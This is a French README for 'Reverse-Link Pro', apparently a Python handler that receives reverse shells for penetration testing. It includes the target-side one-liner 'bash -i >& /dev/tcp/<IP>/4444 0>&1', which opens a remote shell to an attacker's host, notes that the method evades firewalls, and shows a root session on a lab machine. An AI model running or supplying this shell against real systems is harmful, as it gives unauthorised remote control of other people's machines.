# 🛡️ Reverse-Link Pro

> **Handler de Reverse Shell Professionnel**  
> Un outil de contrôle à distance permettant d'établir une connexion stable avec une cible et d'exécuter des commandes système via un tunnel TCP.  
> Python 3 · Socket Programming · Post-Exploitation.

![Python](https://img.shields.io/badge/Python-3.10+-blue?logo=python&logoColor=white)
![Platform](https://img.shields.io/badge/Platform-Kali%20Linux-557C94?logo=kalilinux&logoColor=white)
![Category](https://img.shields.io/badge/Category-Post--Exploitation-purple)

---

## 📋 Présentation

Reverse-Link Pro est un handler (gestionnaire) de connexions entrantes. Dans un scénario de test d'intrusion, il permet de recevoir une connexion initiée par une machine cible (reverse shell).

Cette méthode est particulièrement efficace pour contourner les pare-feux qui bloquent généralement les connexions entrantes mais autorisent les flux sortants.

### 🔑 Fonctionnalités principales

- Écoute Multi-Interface : Capable de binder sur n'importe quelle interface réseau locale.
- Shell Interactif : Interface de commande intuitive pour piloter la cible à distance.
- Gestion de Session : Détection automatique de la connexion et fermeture propre du socket.
- Stabilité : Utilisation de sockets TCP pour garantir la livraison des commandes et des réponses.

---

## ⚙️ Installation & Prérequis

### 📌 Prérequis

Ce script utilise uniquement la bibliothèque standard de Python :
- socket
- argparse

Aucun module externe requis → léger et portable.

### 📥 Installation

```bash
git clone https://github.com/Maxime288/Reverse-Link-Pro.git
cd Reverse-Link-Pro
chmod +x reverse_link.py
```

---

## 🚀 Utilisation

### 1️⃣ Préparation (Machine Attaquant - Kali)

```bash
python3 reverse_link.py -p 4444
```

---

### 2️⃣ Connexion (Machine Cible)

```bash
bash -i >& /dev/tcp/<VOTRE_IP_KALI>/4444 0>&1
```

---

## ⚙️ Options disponibles

| Argument        | Description            | Défaut             |
|----------------|----------------------|--------------------|
| -l, --listen   | Adresse IP d'écoute  | 0.0.0.0            |
| -p, --port     | Port TCP d'écoute    | Requis             |

---

## 🖥️ Aperçu de la session

```
[*] En attente d'une connexion sur 0.0.0.0:4444...
[+] Connexion établie depuis 192.168.1.134

shell@target:~# whoami
root
shell@target:~# hostname
metasploitable
```

---

## 🔬 Détails Techniques

- Architecture : client-serveur inversé
- Protocole : TCP stream
- Mécanisme :
  - socket.accept()
  - boucle interactive envoi/réception

---

## ⚠️ Avertissement Légal

Usage strictement éducatif et tests autorisés uniquement.

Toute utilisation illégale est interdite.
